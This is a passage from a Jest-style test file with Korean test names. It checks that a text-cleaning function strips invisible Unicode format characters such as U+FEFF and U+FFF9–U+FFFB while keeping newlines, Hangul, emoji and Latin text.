  ['U+2069', '\u2069'],
  ['U+FEFF', '\ufeff'],
  ['U+FFF9', '\ufff9'],
  ['U+FFFA', '\ufffa'],
  ['U+FFFB', '\ufffb'],
];

describe('표시용 글 정리: 보이지 않는 형식 문자(#1571)', () => {
  it.each(HIDDEN_FORMAT_CHARS)('%s를 지운다', (_name, ch) => {
    expect(cleanDraftText(`가${ch}나`)).toBe('가나');
  });

  it('줄바꿈·한글·이모지·영문은 남는다', () => {
    expect(cleanDraftText('가나\n다 😀 abc')).toBe('가나\n다 😀 abc');
  });
});
